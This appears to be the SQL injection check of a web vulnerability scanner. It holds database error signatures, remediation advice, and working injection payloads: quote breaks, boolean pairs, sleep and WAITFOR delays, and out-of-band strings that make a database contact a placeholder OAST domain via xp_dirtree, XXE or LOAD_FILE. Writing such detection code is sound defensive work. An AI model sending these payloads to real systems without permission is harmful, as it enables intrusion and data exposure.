// SQL injection (CWE-89): database errors, boolean differences, time delays and out-of-band
// lookups ({{oast:sqli-oob}}, filed when the hit arrives).

fn sql_errors() {
    [
        "You have an error in your SQL syntax", "SQL syntax.*MySQL", "Warning.*mysqli?_",
        "MySqlClient\\.", "PostgreSQL.*ERROR", "Warning.*\\Wpg_", "Npgsql\\.",
        "syntax error at or near", "unterminated quoted string", "ORA-[0-9]{5}",
        "quoted string not properly terminated", "SQLite/JDBCDriver", "SQLite\\.Exception",
        "SQLITE_ERROR", "sqlite3\\.OperationalError", "Unclosed quotation mark after the character string",
        "Microsoft SQL Native Client error", "\\[SQL Server\\]", "ODBC SQL Server Driver",
        "SQLSTATE\\[", "Incorrect syntax near", "DB2 SQL error", "SQLCODE=-?[0-9]+",
        "org\\.hsqldb\\.jdbc", "org\\.h2\\.jdbc", "Sybase message", "com\\.mysql\\.jdbc",
        "org\\.postgresql\\.util\\.PSQLException", "Microsoft OLE DB Provider for SQL Server",
        "near \".+\": syntax error"
    ]
}

fn sql_error(body) {
    for re in sql_errors() {
        let m = regex_find(re, body);
        if m != () {
            return m;
        }
    }
    ""
}

fn remediation() {
    "Use parameterized queries (prepared statements) for every value that reaches SQL; never build queries by string concatenation. Apply least privilege to the database account."
}

fn check(ex) {
    let found = [];
    let base = scan.probe(ex.id);
    let base_err = sql_error(base.body);
    for p in kg_points(ex, 30) {
        let hit = false;
        for q in kg_take(["'", "\"", "')", "\\"]) {
            let r = scan.probe(ex.id, p.id, p.value + q);
            let e = sql_error(r.body);
            if e != "" && base_err == "" {
                found.push(kg_issue("sqli-error", "SQL injection (error-based)", "high", "firm", p, r,
                    "payload " + q + " → " + kg_around(r.body, e),
                    "Appending " + q + " to the value made the response show a database error, so the value reaches an SQL query unescaped.",
                    "89", remediation()));
                hit = true;
                break;
            }
        }
        if hit { continue; }
        // Boolean: a true condition answers like the baseline, a false one does not.
        for pair in kg_take([[p.value + "' AND '1'='1", p.value + "' AND '1'='2"], [p.value + " AND 1=1", p.value + " AND 1=2"]]) {
            let t = scan.probe(ex.id, p.id, pair[0]);
            let f = scan.probe(ex.id, p.id, pair[1]);
            let st = diff(base.x, t.x).similarity;
            let sf = diff(base.x, f.x).similarity;
            if t.status == base.status && st >= 0.95 && sf < 0.8 {
                let t2 = scan.probe(ex.id, p.id, pair[0]);
                if diff(base.x, t2.x).similarity >= 0.95 {
                    found.push(kg_issue("sqli-boolean", "SQL injection (boolean-based)", "high", "tentative", p, f,
                        "true condition similarity " + st + ", false condition " + sf,
                        "A condition that is always true left the response unchanged while an always-false one changed it.",
                        "89", remediation()));
                    hit = true;
                    break;
                }
            }
        }
        // Time: the server waits 5 s.
        if !hit && base.ms <= 3000 {
            for q in kg_time(["' AND SLEEP(5)-- -", "'; WAITFOR DELAY '0:0:5'-- -", "'||pg_sleep(5)-- -", " AND SLEEP(5)", "1; SELECT pg_sleep(5)", "'||DBMS_PIPE.RECEIVE_MESSAGE('kg',5)||'", "' AND 1=(SELECT 1 FROM PG_SLEEP(5))-- -"]) {
                let r = scan.probe(ex.id, p.id, p.value + q);
                if r.ms >= base.ms + 4500 {
                    let again = scan.probe(ex.id, p.id, p.value + q);
                    if again.ms >= base.ms + 4500 {
                        found.push(kg_issue("sqli-time", "SQL injection (time-based)", "high", "firm", p, again,
                            "payload " + q + " delayed the response by " + (again.ms - base.ms) + " ms (twice)",
                            "A database sleep function in the value delayed the response, so the value runs as SQL.",
                            "89", remediation()));
                        hit = true;
                        break;
                    }
                }
            }
        }
        // Out-of-band: the database resolves a fresh OAST domain (filed when the hit arrives).
        if !hit && kg_strength() != "low" {
            for q in [
                "';EXEC master..xp_dirtree '//{{oast:sqli-oob}}/a'-- -",
                "'||(SELECT EXTRACTVALUE(xmltype('<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY % k SYSTEM \"http://{{oast:sqli-oob}}/\">%k;]>'),'/l') FROM dual)||'",
                "' AND LOAD_FILE(CONCAT('\\\\\\\\','{{oast:sqli-oob}}','\\\\a'))-- -"
            ] {
                kg_blind(ex.id, p.id, p.value + q, #{});
            }
        }
    }
    found
}
